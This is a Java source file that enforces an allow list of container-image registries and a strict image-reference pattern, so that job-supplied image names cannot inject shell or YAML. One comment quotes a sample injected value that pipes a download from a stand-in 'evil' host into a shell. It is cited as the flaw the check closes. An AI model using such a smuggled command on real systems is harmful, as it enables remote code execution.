package graal.systems.system;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 LAYER4
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import java.util.Collection;
import java.util.List;
import java.util.Objects;
import java.util.regex.Pattern;

/**
 * Allow list of the registries an explicit {@code docker_image} may come from (review of
 * 2026-09-28, R0.5). Before, an arbitrary {@code docker_image} took precedence over the type's image for
 * all job types: any {@code docker.io/…} went into {@code graal-run}.
 *
 * <p>{@value #PROPERTY} property ({@code GRAAL_RUNTIME_ALLOWED_REGISTRIES}), comma-separated list of
 * prefixes. A prefix without a trailing {@code /} gets one:
 * {@code registry.example.com} does not let {@code registry.example.com.evil/…} through.
 * The images configured by the operator ({@code graal.runtime.images.*}) do not go through here.</p>
 *
 * <p><strong>No default registry</strong> (DP-1, 2026-11-12): {@link #DEFAULT} is EMPTY, so
 * no explicit {@code docker_image} is admitted until the installation names its registries.
 * The chart derives them from {@code global.imageRegistry}; before, the default was the registry of one
 * operator, written here.</p>
 */
public final class ImageRegistryAllowlist {

    public static final String PROPERTY = "graal.runtime.allowed-registries";
    /** Empty: no registry admitted until the installation names one (closed by default). */
    public static final String DEFAULT = "";

    private ImageRegistryAllowlist() {
    }

    /**
     * The grammar of an image reference, on the RAW value (never {@code trim()}: the stored value
     * is the one the templates render). Registry (with optional port), path, tag and
     * digest; no space, no newline, no shell or YAML metacharacter. An image ends up in
     * shell ({@code flink.run.sh.ftl}, {@code spark.run.sh.ftl}) and in unquoted YAML
     * ({@code pod.yaml.ftl}, {@code dask.kubernetes.yaml.ftl}): an allowed prefix followed by
     * {@code ;curl evil|sh} passed the prefix check alone (security review of 2026-09-29).
     */
    public static final Pattern IMAGE_REFERENCE = Pattern.compile(
            "[a-z0-9.-]+(:[0-9]+)?/[a-z0-9._/-]+(:[A-Za-z0-9._-]{1,128})?(@sha256:[a-f0-9]{64})?");

    /** True if the raw value is a well-formed image reference (FULL match). */
    public static boolean isWellFormed(String image) {
        return image != null && IMAGE_REFERENCE.matcher(image).matches();
    }

    /**
     * True if the image is well formed AND starts with one of the prefixes (an empty list allows
     * nothing).
     */
    public static boolean isAllowed(String image, Collection<String> prefixes) {
        if (!isWellFormed(image) || prefixes == null) {
            return false;
        }
        return prefixes.stream()
                .filter(Objects::nonNull)
                .map(String::trim)
                .filter(p -> !p.isEmpty())
                .map(p -> p.endsWith("/") ? p : p + "/")
                .anyMatch(image::startsWith);
    }

    /**
     * Nothing if the image is absent or allowed; otherwise 400: {@code INVALID_IMAGE} if the value
     * is not an image reference (the value is not copied into the message),
     * {@code IMAGE_REGISTRY_NOT_ALLOWED} if the registry is not in the list.
     */
    public static void check(String image, Collection<String> prefixes) {
        if (image == null || image.isEmpty()) {
            return;
        }
        if (!isWellFormed(image)) {
            throw StandardErrorCodes.INVALID_IMAGE.wrapAsException("docker_image");
        }
        if (!isAllowed(image, prefixes)) {
            throw StandardErrorCodes.IMAGE_REGISTRY_NOT_ALLOWED.wrapAsException(image, String.join(", ", prefixes));
        }
    }

    /**
     * All the images a job designates itself: {@code options.docker_image} and, for a {@code docker}
     * job, {@code options.image} (rendered as is by {@code pod.yaml.ftl}) and the image of each of
     * its {@code init_steps}.
     */
    public static void checkJob(Job job, Collection<String> prefixes) {
        if (job == null || job.getOptions() == null) {
            return;
        }
        check(job.getOptions().getDockerImage(), prefixes);
        if (job.getOptions() instanceof DockerOptions docker) {
            check(docker.getImage(), prefixes);
            DockerInitStep.images(docker.getInitSteps()).forEach(image -> check(image, prefixes));
        }
    }

    /**
     * True if the list is EMPTY (no constraint) or if the image starts with one of the prefixes, normalized
     * as in {@link #isAllowed} — without grammar check. For images set by the OPERATOR
     * (managed databases, dedicated engines: {@code graal.datawarehouse.managed.image-registries}), where an empty
     * list means "no admission rule to mirror", not "nothing is admitted".
     */
    public static boolean underAnyOrUnconstrained(String image, Collection<String> prefixes) {
        List<String> normalized = prefixes == null ? List.of() : prefixes.stream()
                .filter(Objects::nonNull)
                .map(String::trim)
                .filter(p -> !p.isEmpty())
                .map(p -> p.endsWith("/") ? p : p + "/")
                .toList();
        return normalized.isEmpty() || (image != null && normalized.stream().anyMatch(image::startsWith));
    }

    /** Reading of a property value {@code a/,b/}. */
    public static List<String> parse(String value) {
        if (value == null) {
            return List.of();
        }
        return List.of(value.split(",")).stream().map(String::trim).filter(s -> !s.isEmpty()).toList();
    }
}
